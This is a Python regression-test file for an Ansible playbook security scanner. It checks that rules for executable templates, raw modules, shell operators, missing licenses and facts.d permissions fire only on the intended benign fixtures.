def test_block_without_ignore_errors_on_shell_still_triggers(tmp_path: Path) -> None:
    (tmp_path / "play.yml").write_text(
        "---\n"
        "- name: install and start\n"
        "  block:\n"
        "    - name: install\n"
        "      ansible.builtin.apt:\n"
        "        name: nginx\n"
        "        state: present\n"
        "    - name: start\n"
        "      ansible.builtin.shell: systemctl start nginx\n"
    )
    assert "ansible_block_without_rescue_or_always" in _fp_scan_rule_ids(tmp_path)


def test_template_mode_executable_does_not_cross_task_boundary(tmp_path: Path) -> None:
    """The ``template_mode_executable_to_system_path`` regex must not
    span two tasks: a ``template:`` task with ``mode: 0644`` followed
    later by an unrelated ``copy:`` with ``mode: 0755`` is two
    separate, both-correct tasks.
    """
    (tmp_path / "play.yml").write_text(
        "---\n"
        "- name: install config\n"
        "  ansible.builtin.template:\n"
        "    src: app.conf.j2\n"
        "    dest: /etc/app/app.conf\n"
        "    mode: '0644'\n"
        "  register: config\n"
        "\n"
        "- name: install binary\n"
        "  ansible.builtin.copy:\n"
        "    src: bin/app\n"
        "    dest: /usr/local/bin/app\n"
        "    mode: '0755'\n"
    )
    assert "template_mode_executable_to_system_path" not in _fp_scan_rule_ids(tmp_path)


def test_template_to_facts_d_path_does_not_trigger_executable_rule(
    tmp_path: Path,
) -> None:
    """``/etc/ansible/facts.d/<name>.fact`` MUST be executable -
    Ansible runs them at fact gather and parses stdout as JSON. The
    canonical 0755 deployment to that path is not a finding.
    """
    (tmp_path / "play.yml").write_text(
        "---\n"
        "- name: ship local fact\n"
        "  ansible.builtin.template:\n"
        "    src: facts.d/app.fact.j2\n"
        "    dest: /etc/ansible/facts.d/app.fact\n"
        "    owner: root\n"
        "    group: root\n"
        "    mode: '0755'\n"
    )
    assert "template_mode_executable_to_system_path" not in _fp_scan_rule_ids(tmp_path)


def test_template_to_usr_local_bin_executable_still_triggers(tmp_path: Path) -> None:
    (tmp_path / "play.yml").write_text(
        "---\n"
        "- name: ship templated script\n"
        "  ansible.builtin.template:\n"
        "    src: scripts/run.sh.j2\n"
        "    dest: /usr/local/bin/run.sh\n"
        "    owner: root\n"
        "    group: root\n"
        "    mode: '0755'\n"
    )
    assert "template_mode_executable_to_system_path" in _fp_scan_rule_ids(tmp_path)


def test_galaxy_info_with_license_below_short_window_does_not_trigger(
    tmp_path: Path,
) -> None:
    """``role_meta_galaxy_info_missing_license`` must look ahead far
    enough to find ``license:`` even when ``galaxy_info:`` lives 10+
    lines into the file. Window 30 covers the SPDX-header-on-top
    convention used by debops, dev-sec.hardening, etc.
    """
    role = tmp_path / "myrole"
    (role / "meta").mkdir(parents=True)
    (role / "meta" / "main.yml").write_text(
        "---\n"
        "# Copyright (C) 2024 Example <example@example.com>\n"
        "# Copyright (C) 2024 Example <https://example.com/>\n"
        "# SPDX-License-Identifier: GPL-3.0-only\n"
        "\n"
        "# Ensure that custom plugins are available\n"
        "collections: ['example.example']\n"
        "\n"
        "dependencies: []\n"
        "\n"
        "galaxy_info:\n"
        "\n"
        "  author: 'Example'\n"
        "  description: 'Example role'\n"
        "  company: 'Example Co'\n"
        "  license: 'GPL-3.0-only'\n"
        "  min_ansible_version: '2.10'\n"
    )
    assert "role_meta_galaxy_info_missing_license" not in _fp_scan_rule_ids(tmp_path)


def test_galaxy_info_actually_missing_license_still_triggers(tmp_path: Path) -> None:
    role = tmp_path / "myrole"
    (role / "meta").mkdir(parents=True)
    (role / "meta" / "main.yml").write_text(
        "---\n"
        "galaxy_info:\n"
        "  author: example\n"
        "  description: example role\n"
        "  min_ansible_version: '2.10'\n"
        "  platforms:\n"
        "    - name: Ubuntu\n"
        "      versions: ['all']\n"
    )
    assert "role_meta_galaxy_info_missing_license" in _fp_scan_rule_ids(tmp_path)


def test_raw_key_in_defaults_does_not_trigger_raw_module_usage(tmp_path: Path) -> None:
    """``raw:`` as a YAML dict key inside ``defaults/main.yml`` is
    role-author-defined data (e.g. a ``divert``/``raw`` config
    schema), not the Ansible ``raw:`` MODULE. The rule's path scope
    keeps it out of ``defaults/`` / ``vars/`` / ``meta/``.
    """
    role = tmp_path / "myrole"
    (role / "defaults").mkdir(parents=True)
    (role / "defaults" / "main.yml").write_text(
        "---\n"
        "myrole_diversions:\n"
        "  security:\n"
        "    type: 'divert'\n"
        "    raw: |\n"
        "      # Diverted content for /etc/foo.conf\n"
        "      key = value\n"
    )
    assert "raw_module_usage" not in _fp_scan_rule_ids(tmp_path)


def test_raw_module_in_tasks_still_triggers(tmp_path: Path) -> None:
    role = tmp_path / "myrole"
    (role / "tasks").mkdir(parents=True)
    (role / "tasks" / "main.yml").write_text(
        "---\n- name: bootstrap python\n  ansible.builtin.raw: apt-get install -y python3\n"
    )
    assert "raw_module_usage" in _fp_scan_rule_ids(tmp_path)


def test_command_with_ampersand_inside_awk_quotes_does_not_trigger(
    tmp_path: Path,
) -> None:
    """``command:`` does not go through ``/bin/sh`` so quoted shell
    metacharacters are passed verbatim to the embedded interpreter.
    ``awk 'BEGIN{a=0}/foo/&&/bar/{print}'`` has ``&&`` inside a
    single-quoted span; ``command:`` never sees it as an operator.
    """
    (tmp_path / "play.yml").write_text(
        "---\n"
        "- name: scan\n"
        "  ansible.builtin.command: awk 'BEGIN{a=0}/foo/&&/bar/{print}' /etc/hosts\n"
        "  changed_when: false\n"
    )
    assert "command_module_with_shell" not in _fp_scan_rule_ids(tmp_path)


def test_command_with_ampersand_inside_multiline_awk_quotes_does_not_trigger(
    tmp_path: Path,
) -> None:
    """When the opening ``'`` is on the same line as ``command:`` but
    the closing ``'`` is on a continuation line, the rest of the
    matched line is still inside the quoted span from the shell's
    perspective.
    """
    (tmp_path / "play.yml").write_text(
        "---\n"
        "- name: scan\n"
        "  ansible.builtin.command: awk 'BEGIN{a=0}!/^#/&&(/^foo/||\n"
        "                /\\sfoo\\s/){a++}END{print a}' /etc/hosts\n"
        "  changed_when: false\n"
    )
    assert "command_module_with_shell" not in _fp_scan_rule_ids(tmp_path)


def test_command_with_unquoted_pipe_still_triggers(tmp_path: Path) -> None:
    (tmp_path / "play.yml").write_text(
        "---\n- name: pipe\n  ansible.builtin.command: echo hello | grep h\n  changed_when: false\n"
    )
    assert "command_module_with_shell" in _fp_scan_rule_ids(tmp_path)


def test_facts_d_static_root_owned_does_not_trigger_injection(tmp_path: Path) -> None:
    """A facts.d deploy with a static role-relative ``src:``,
    ``owner: root``, and a non-world-writable ``mode:`` is the
    canonical safe pattern - the role IS the source-of-truth.
    """
    role = tmp_path / "myrole"
    (role / "tasks").mkdir(parents=True)
    (role / "tasks" / "main.yml").write_text(
        "---\n"
        "- name: ship local fact\n"
        "  ansible.builtin.template:\n"
        "    src: facts.d/myrole.fact.j2\n"
        "    dest: /etc/ansible/facts.d/myrole.fact\n"
        "    owner: root\n"
        "    group: root\n"
        "    mode: '0755'\n"
    )
    assert "facts_d_injection" not in _fp_scan_rule_ids(tmp_path)


def test_facts_d_world_writable_still_triggers_injection(tmp_path: Path) -> None:
    role = tmp_path / "myrole"
    (role / "tasks").mkdir(parents=True)
    (role / "tasks" / "main.yml").write_text(
        "---\n"
        "- name: world-writable fact\n"
        "  ansible.builtin.template:\n"
        "    src: facts.d/myrole.fact.j2\n"
        "    dest: /etc/ansible/facts.d/myrole.fact\n"
        "    owner: root\n"
        "    group: root\n"
        "    mode: '0777'\n"
    )
    assert "facts_d_injection" in _fp_scan_rule_ids(tmp_path)


def main():
    print("=" * 60)
    print("Ansible Security Scanner - Regression Tests")
    print("=" * 60)

    all_ids = _collect_all_rule_ids()
    results = []

    print(f"\nTotal pattern IDs: {len(all_ids)}")

    # Test 1: bad_example coverage
    print("\n[1] Bad example full coverage test")
    target = TESTS_DIR / "bad_example.yml"
    if target.exists():
        data = _run_scan(target)
        triggered = {f["rule_id"] for f in data.get("findings", [])}
        missing = sorted(all_ids - triggered)
        print(f"  Triggered: {len(triggered)} / {len(all_ids)}")
        if missing:
            print(f"  MISSING ({len(missing)}):")
            for m in missing:
                print(f"    - {m}")
        ok = len(missing) == 0
        print(f"  Result: {'PASS' if ok else 'FAIL'}")
        results.append(ok)
    else:
        print(f"  SKIP - {target} not found")

    # Test 2: clean_example zero findings
    print("\n[2] Clean example zero-findings test")
    target = TESTS_DIR / "clean_example.yml"
    if target.exists():
        data = _run_scan(target)
        findings = data.get("findings", [])
        print(f"  Findings: {len(findings)}")
        if findings:
            for f in findings[:10]:
                print(f"    {f['rule_id']}: line {f['line_number']}")
        ok = len(findings) == 0
        print(f"  Result: {'PASS' if ok else 'FAIL'}")
        results.append(ok)
    else:
        print(f"  SKIP - {target} not found")

    # Test 3: no duplicate IDs
    print("\n[3] Duplicate pattern ID test")
    seen = {}
    dupes = 0
    for yml in sorted(PATTERNS_DIR.glob("*.yml")):
        data = yaml.safe_load(yml.read_text())
        for p in data.get("patterns", []):
            pid = p["id"]
            if pid in seen:
                print(f"    DUPE: {pid} in {seen[pid]} and {yml.name}")
                dupes += 1
            seen[pid] = yml.name
    print(f"  Duplicates: {dupes}")
    print(f"  Result: {'PASS' if dupes == 0 else 'FAIL'}")
    results.append(dupes == 0)

    # Test 4: all regexes compile
    print("\n[4] Regex compilation test")
    errors = 0
    for yml in sorted(PATTERNS_DIR.glob("*.yml")):
        data = yaml.safe_load(yml.read_text())
        for p in data.get("patterns", []):
            try:
                re.compile(p["regex"], re.IGNORECASE)
            except re.error as e:
                print(f"    BROKEN: {p['id']} in {yml.name}: {e}")
                errors += 1
    print(f"  Errors: {errors}")
    print(f"  Result: {'PASS' if errors == 0 else 'FAIL'}")
    results.append(errors == 0)

    # Test 5: all output formats valid
    print("\n[5] Output format validation test")
    target = TESTS_DIR / "bad_example.yml"
    if target.exists():
        format_failures = []
        for fmt, validator in FORMAT_VALIDATORS.items():
            try:
                output = _run_scan_raw(target, fmt)
                validator(output)
                print(f"    {fmt:10s} OK")
            except Exception as exc:
                print(f"    {fmt:10s} FAIL - {type(exc).__name__}: {exc}")
                format_failures.append(fmt)
        ok = not format_failures
        print(f"  Failures: {len(format_failures)}")
        print(f"  Result: {'PASS' if ok else 'FAIL'}")
        results.append(ok)
    else:
        print(f"  SKIP - {target} not found")

    print("\n" + "=" * 60)
    if all(results):
        print("ALL TESTS PASSED")
        sys.exit(0)
    else:
        print("SOME TESTS FAILED")
        sys.exit(1)


if __name__ == "__main__":
    main()
